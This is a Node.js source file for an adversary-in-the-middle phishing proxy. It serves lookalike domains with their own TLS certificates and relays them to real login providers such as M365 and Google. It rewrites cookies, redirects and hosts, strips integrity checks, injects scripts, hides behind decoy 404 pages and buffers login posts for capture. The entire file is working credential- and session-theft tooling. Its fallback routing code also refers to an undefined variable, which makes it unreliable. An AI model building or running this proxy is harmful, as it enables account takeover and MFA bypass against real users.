'use strict';

// HTTP + HTTPS listener with host routing.
//
// Two listening sockets:
//   * HTTPS (default 8443) — TLS with a per-base-domain leaf, SNI-driven.
//   * HTTP  (default 8080) — 301 to the HTTPS host for the same path, or ACME
//     HTTP-01 challenges in phase 8.
//
// Routing is by Host header through a phishlet's host map. Unknown hosts get a
// decoy 404 (the cloak gate may also serve one earlier). Everything upstream
// goes through `https.request` with SNI pinned to the origin host.

const http = require('http');
const https = require('https');
const tls = require('tls');
const zlib = require('zlib');
const { URL } = require('url');

const { streamHtml, buildHostMap, mapHost, rewriteUrl } = require('./rewrite');
const { rewriteSetCookieList } = require('./cookies');
const { getCA } = require('../certs');

const DEFAULT_USER_AGENT =
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';

const HOP_BY_HOP = new Set([
  'connection', 'keep-alive', 'proxy-authenticate', 'proxy-authorization',
  'te', 'trailer', 'transfer-encoding', 'upgrade', 'proxy-connection'
]);

const REWRITE_HEADERS = new Set([
  'content-length', 'content-encoding', 'etag', 'last-modified', 'content-md5',
  'accept-ranges', 'content-range', 'digest'
]);

function stripPort(host) {
  if (!host) return '';
  const h = String(host).trim().toLowerCase();
  const m = /^\[([^\]]+)\](?::\d+)?$/.exec(h);
  if (m) return m[1];
  const i = h.lastIndexOf(':');
  if (i > -1 && /^\d+$/.test(h.slice(i + 1))) return h.slice(0, i);
  return h;
}

function parseCookies(h) {
  return String(h || '').split(';').map((s) => s.trim()).filter(Boolean);
}

// Pick the right decoder for an upstream Content-Encoding, or null when the
// body is already identity. `br` needs Node's brotli; all three are built in.
function decoderFor(encoding) {
  const enc = String(encoding || '').trim().toLowerCase();
  if (!enc || enc === 'identity') return null;
  if (enc === 'gzip' || enc === 'x-gzip') return zlib.createGunzip();
  if (enc === 'deflate') return zlib.createInflate();
  if (enc === 'br') return zlib.createBrotliDecompress();
  return null;
}

// Where a given request is going. Optionally overridden by the phishlet.
function resolveUpstream(phishlet, phishHost, pathWithQuery) {
  const base = phishlet.baseDomain;
  for (const h of phishlet.hosts) {
    const phish = h.phish_sub ? `${h.phish_sub}.${base}` : base;
    if (phishHost === phish || phishHost.endsWith(`.${phish}`)) {
      const origHost = h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain;
      return { origHost, scheme: 'https', landing: h.landing, entry: h };
    }
  }
    // Fallback: apex -> first host, so a bare base-domain hit still lands on
    // the primary login page instead of a 502.
    if (first && phishHost === base) {
      const origHost = first.orig_sub ? `${first.orig_sub}.${first.domain}` : first.domain;
      return { origHost, scheme: 'https', landing: first.landing, entry: first };
    }
    return null;
}

class ProxyServer {
  constructor(options = {}) {
    this.httpsPort = options.httpsPort || 8443;
    this.httpPort = options.httpPort || 8080;
    this.bind = options.bind || '0.0.0.0';
    this.ca = options.ca || getCA({ dir: options.certDir });
    this.phishlets = options.phishlets || [];
    this.log = options.log || (() => {});
    this.onRequest = options.onRequest || (() => {});
    this.onResponse = options.onResponse || (() => {});
    this.timeout = options.timeout || 25000;
    this.hostOverrides = new Map();
    this.httpServer = null;
    this.httpsServer = null;
    this.requests = 0;
    this.upstreamErrors = 0;
  }

  // -------------------------------------------------------------- lifecycle

  start() {
    return new Promise((resolve, reject) => {
      try {
        for (const p of this.phishlets) this.addPhishlet(p);
        this.httpsServer = https.createServer({
          SNICallback: (servername, cb) => {
            try {
              const ctx = this.ca.secureContextFor(servername, tls);
              cb(null, ctx || undefined);
            } catch (err) {
              cb(err);
            }
          },
          cert: this.primaryCert().certPem,
          key: this.primaryCert().keyPem,
          minVersion: 'TLSv1.2'
        }, (req, res) => this.handle(req, res, true));

        this.httpServer = http.createServer((req, res) => this.handle(req, res, false));

        let pending = 2;
        const done = (err) => {
          if (err) return reject(err);
          pending--;
          if (pending === 0) resolve({ httpsPort: this.httpsPort, httpPort: this.httpPort });
        };
        this.httpsServer.on('error', done);
        this.httpServer.on('error', done);
        this.httpsServer.listen(this.httpsPort, this.bind, () => done());
        this.httpServer.listen(this.httpPort, this.bind, () => done());
      } catch (err) {
        reject(err);
      }
    });
  }

  primaryCert() {
    const first = this.phishlets[0];
    const domain = first ? first.baseDomain : 'localhost';
    return this.ca.leafFor(domain);
  }

  stop() {
    const close = (server) => new Promise((resolve) => {
      if (!server) return resolve();
      server.close(() => resolve());
      // Sockets keep the server alive; destroy them so a smoke run exits.
      if (server.closeAllConnections) server.closeAllConnections();
    });
    return Promise.all([close(this.httpsServer), close(this.httpServer)]).then(() => {
      this.httpsServer = null;
      this.httpServer = null;
    });
  }

  addPhishlet(phishlet) {
    const existing = this.phishlets.findIndex((p) => p.name === phishlet.name);
    if (existing > -1) this.phishlets[existing] = phishlet;
    else this.phishlets.push(phishlet);
    // Make sure every host has a cert before the first request.
    this.ca.leafFor(phishlet.baseDomain);
  }

  removePhishlet(name) {
    this.phishlets = this.phishlets.filter((p) => p.name !== name);
  }

  phishletForHost(host) {
    const h = stripPort(host);
    // Exact phish host, or an explicit apex match. Anything else that merely
    // shares the apex is drift we cannot route yet, and drift gets a decoy
    // rather than the wrong phishlet's login page.
    for (const p of this.phishlets) {
      if (p.baseDomain === h) return p;
      for (const entry of p.hosts) {
        const phish = entry.phish_sub ? `${entry.phish_sub}.${p.baseDomain}` : p.baseDomain;
        if (h === phish) return p;
      }
    }
    // A subdomain of a phish host (e.g. `cdn.login.aitm.test`) still belongs
    // to that phishlet; it will map upstream by the same parent rule.
    for (const p of this.phishlets) {
      for (const entry of p.hosts) {
        const phish = entry.phish_sub ? `${entry.phish_sub}.${p.baseDomain}` : p.baseDomain;
        if (h.endsWith(`.${phish}`)) return p;
      }
    }
    return null;
  }

  // ---------------------------------------------------------------- routing

  handle(req, res, secure) {
    this.requests++;
    const started = Date.now();
    const host = stripPort(req.headers.host);
    const url = req.url || '/';

    const record = {
      id: `r${this.requests}`,
      at: started,
      method: req.method,
      host,
      url,
      secure,
      ua: req.headers['user-agent'] || '',
      referer: req.headers.referer || '',
      status: 0,
      upstream: null,
      bytes: 0,
      ms: 0
    };

    const finish = () => {
      record.ms = Date.now() - started;
      this.onResponse(record);
      this.log('request', record);
    };

    res.on('finish', finish);

    if (!secure) {
      // Plain HTTP: redirect to the TLS port. If we are on 443/80 the port is
      // implicit; otherwise it has to be spelled out.
      const hostHeader = stripPort(req.headers.host);
      if (!hostHeader) {
        res.writeHead(400, { 'content-type': 'text/plain' });
        return res.end('bad host');
      }
      const suffix = this.httpsPort === 443 ? '' : `:${this.httpsPort}`;
      const target = `https://${hostHeader}${suffix}${url}`;
      record.status = 301;
      record.upstream = target;
      res.writeHead(301, { location: target, 'content-length': 0 });
      return res.end();
    }

    return this.handleSecure(req, res, record, host, url);
  }

  handleSecure(req, res, record, host, url) {
    const phishlet = this.phishletForHost(host);
    if (!phishlet) {
      record.status = 404;
      return this.sendDecoy(res, 404, 'Not Found');
    }

    // Landing redirect: hit the apex and there is a configured landing path.
    const route = resolveUpstream(phishlet, host, url);
    if (!route) {
      record.status = 404;
      return this.sendDecoy(res, 404, 'Not Found');
    }

    const override = this.hostOverrides.get(host);
    const origHost = override || route.origHost;

    let targetPath = url;
    const onlyPath = url === '/' || url === '';
    if (onlyPath && route.landing) targetPath = route.landing;

    record.upstream = `https://${origHost}${targetPath}`;
    record.phishlet = phishlet.name;
    record.origHost = origHost;

    return this.forward(req, res, record, {
      phishlet,
      host,
      origHost,
      path: targetPath
    });
  }

  sendDecoy(res, status, title) {
    const body = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>${title}</title>` +
      '<style>body{font-family:Segoe UI,system-ui,sans-serif;background:#fafafa;color:#333;' +
      'display:flex;align-items:center;justify-content:center;height:100vh;margin:0}' +
      'main{text-align:center}h1{font-weight:400;font-size:22px}p{color:#777;font-size:14px}</style>' +
      `</head><body><main><h1>${title}</h1><p>The page you requested could not be found.</p></main></body></html>`;
    res.writeHead(status, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      'cache-control': 'no-store'
    });
    res.end(body);
  }

  // --------------------------------------------------------------- upstream

  buildUpstreamHeaders(req, phishlet, origHost, bodyLength) {
    const out = {};
    for (const [k, v] of Object.entries(req.headers)) {
      const name = k.toLowerCase();
      if (HOP_BY_HOP.has(name)) continue;
      if (name === 'host') continue;
      out[name] = v;
    }
    out.host = origHost;
    // The IdP must see a browser-shaped request; a missing/odd UA is the
    // fastest way to get an M365 "something went wrong" page.
    if (!out['user-agent'] || !out['user-agent'].trim()) out['user-agent'] = DEFAULT_USER_AGENT;
    // We re-stream the body, so framing headers from the client are stale.
    if (bodyLength !== undefined) out['content-length'] = String(bodyLength);
    if (!out['accept-language']) out['accept-language'] = 'en-US,en;q=0.9';
    return out;
  }

  rewriteLocation(value, phishlet, phishHost) {
    if (typeof value !== 'string') return value;
    // Absolute URLs are host-mapped like any other link.
    if (/^https?:\/\//i.test(value)) {
      return rewriteUrl(value, phishlet.hostMap);
    }
    // Root-relative stays on the phish host; the browser is already there.
    return value;
  }

  forward(req, res, record, ctx) {
    const { phishlet, origHost, host } = ctx;

    // Buffer only request bodies that must be inspected (form posts) — the
    // capture engine needs them anyway, and login posts are small.
    const chunks = [];
    let tooBig = false;
    const MAX_BODY = phishlet.maxBodyBytes || 4 * 1024 * 1024;

    req.on('data', (c) => {
      if (tooBig) return;
      chunks.push(c);
      if (chunks.reduce((n, b) => n + b.length, 0) > MAX_BODY) tooBig = true;
    });

    req.on('end', () => {
      const body = Buffer.concat(chunks);
      const upstreamHeaders = this.buildUpstreamHeaders(req, phishlet, origHost, body.length);

      const opts = {
        method: req.method,
        host: origHost,
        servername: origHost,
        port: 443,
        path: ctx.path,
        headers: upstreamHeaders,
        timeout: this.timeout,
        rejectUnauthorized: true,
        minVersion: 'TLSv1.2'
      };

      let upstream;
      try {
        upstream = https.request(opts);
      } catch (err) {
        this.upstreamErrors++;
        record.status = 502;
        return this.sendDecoy(res, 502, 'Bad Gateway');
      }

      upstream.on('timeout', () => upstream.destroy(new Error('upstream timeout')));
      upstream.on('error', (err) => {
        this.upstreamErrors++;
        record.status = 502;
        record.error = err.message;
        if (!res.headersSent) this.sendDecoy(res, 502, 'Bad Gateway');
        else res.end();
      });

      upstream.on('response', (upRes) => {
        this.relay(upRes, res, record, ctx, body);
      });

      if (body.length) upstream.write(body);
      upstream.end();
    });
  }

  relay(upRes, res, record, ctx, reqBody) {
    const { phishlet, origHost, host } = ctx;
    record.status = upRes.statusCode;
    res.statusCode = upRes.statusCode;

    const headers = {};
    for (const [k, v] of Object.entries(upRes.headers)) {
      const name = k.toLowerCase();
      if (HOP_BY_HOP.has(name)) continue;
      headers[name] = v;
    }

    // Cookies: rewrite every Set-Cookie for our host (see cookies.js).
    if (headers['set-cookie']) {
      const values = Array.isArray(headers['set-cookie']) ? headers['set-cookie'] : [headers['set-cookie']];
      headers['set-cookie'] = rewriteSetCookieList(values, {
        baseDomain: phishlet.baseDomain,
        phishHost: host,
        origHost,
        origDomains: phishlet.domains || []
      });
    }

    if (headers.location) headers.location = this.rewriteLocation(headers.location, phishlet, host);

    // Same-origin-ish CORS: the browser now sees our hosts, not Google's.
    if (headers['access-control-allow-origin']) {
      const v = headers['access-control-allow-origin'];
      headers['access-control-allow-origin'] = v === '*' ? '*' : 'null';
    }

    const contentType = String(headers['content-type'] || '').toLowerCase();
    const isHtml = contentType.includes('text/html') || contentType.includes('application/xhtml');
    const isCss = contentType.includes('text/css');
    const isJs = /javascript|ecmascript/.test(contentType);
    const isText = isHtml || isCss || isJs;

    // Upstream almost always compresses. The rewriter needs decoded bytes, so
    // text responses get a decode stage and are re-framed as identity. Binary
    // responses are forwarded untouched, compression and all.
    const decoder = isText ? decoderFor(headers['content-encoding']) : null;
    const body = decoder ? upRes.pipe(decoder) : upRes;

    this.onRequest({
      ...record,
      upstreamStatus: upRes.statusCode,
      contentType
    });

    if (!isText) {
      // Binary/streamed payloads pass through byte-for-byte.
      for (const [k, v] of Object.entries(headers)) {
        if (REWRITE_HEADERS.has(k) && k !== 'content-length') continue;
        try {
          res.setHeader(k, v);
        } catch (err) {
          // Invalid header from upstream: skip it rather than kill the socket.
        }
      }
      let bytes = 0;
      body.on('data', (c) => {
        bytes += c.length;
        if (!res.write(c)) body.pause();
      });
      res.on('drain', () => body.resume());
      body.on('end', () => {
        record.bytes = bytes;
        res.end();
      });
      body.on('error', () => {
        try {
          res.end();
        } catch (err) {
          /* socket already gone */
        }
      });
      return;
    }

    // Text: strip framing headers (we re-frame), keep the rest.
    delete headers['content-length'];
    delete headers['content-encoding'];
    delete headers.etag;
    delete headers['last-modified'];
    headers['content-type'] = isHtml
      ? (contentType.includes('charset') ? headers['content-type'] : `${headers['content-type']}; charset=utf-8`)
      : headers['content-type'];

    for (const [k, v] of Object.entries(headers)) {
      try {
        res.setHeader(k, v);
      } catch (err) {
        // ignore invalid header
      }
    }

    if (isCss || isJs) {
      // Whole-body rewrite: these need host substitution across the file, and
      // vendored bundles can reference hosts in string concatenations that a
      // tokenizer would split wide open.
      const chunks = [];
      body.on('data', (c) => chunks.push(c));
      body.on('end', () => {
        const text = Buffer.concat(chunks).toString('utf8');
        const rewritten = phishlet.rewriteText(text);
        record.bytes = Buffer.byteLength(rewritten);
        res.end(Buffer.from(rewritten, 'utf8'));
      });
      body.on('error', () => {
        try {
          res.end();
        } catch (err) {
          /* socket already gone */
        }
      });
      return;
    }

    const stream = streamHtml({
      hostMap: phishlet.hostMap,
      policy: phishlet.rewritePolicy,
      injectJs: phishlet.injectJs || '',
      baseHref: `https://${host}/`
    });

    stream.on('error', () => {
      // A malformed document still needs to terminate the response.
      try {
        res.end();
      } catch (err) {
        /* socket already gone */
      }
    });

    let bytes = 0;
    stream.on('data', (c) => {
      bytes += c.length;
      if (!res.write(c)) stream.pause();
    });
    res.on('drain', () => stream.resume());
    stream.on('end', () => {
      record.bytes = bytes;
      res.end();
    });

    body.on('data', (c) => {
      if (!stream.write(c)) body.pause();
    });
    stream.on('drain', () => body.resume());
    body.on('end', () => stream.end());
    body.on('error', () => {
      try {
        stream.end();
      } catch (err) {
        /* socket already gone */
      }
    });
  }
}

// Build the runtime shape the proxy expects out of a raw phishlet document.
function compilePhishlet(doc, options = {}) {
  const baseDomain = doc.base_domain || options.baseDomain || 'aitm.test';
  const hosts = (doc.proxy_hosts || []).map((h) => ({
    orig_sub: h.orig_sub || '',
    phish_sub: h.phish_sub || '',
    domain: h.domain,
    landing: h.landing || '/',
    rewrite_policy: h.rewrite_policy || {}
  }));
  const hostMap = buildHostMap(hosts, baseDomain);
  const policy = Object.assign({
    strip_integrity: true,
    rewrite_js: true,
    rewrite_css: true,
    strip_csp_meta: false,
    inject_base: false
  }, doc.rewrite_policy || {});

  const replaceHosts = (text) => {
    if (typeof text !== 'string') return text;
    return text.replace(/[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?)+/g, (token) => {
      if (/^\d+(?:\.\d+)+$/.test(token)) return token;
      return mapHost(token, hostMap) || token;
    });
  };

  return {
    name: doc.name,
    baseDomain,
    hosts,
    hostMap,
    domains: [...new Set(hosts.map((h) => h.domain))],
    rewritePolicy: policy,
    injectJs: doc.inject_js || '',
    authUrls: doc.auth_urls || [],
    credentialKeys: doc.credential_keys || {},
    capture: doc.capture || [],
    cloak: doc.cloak || {},
    rewriteText: replaceHosts
  };
}

module.exports = {
  ProxyServer,
  compilePhishlet,
  resolveUpstream,
  stripPort,
  parseCookies,
  DEFAULT_USER_AGENT
};
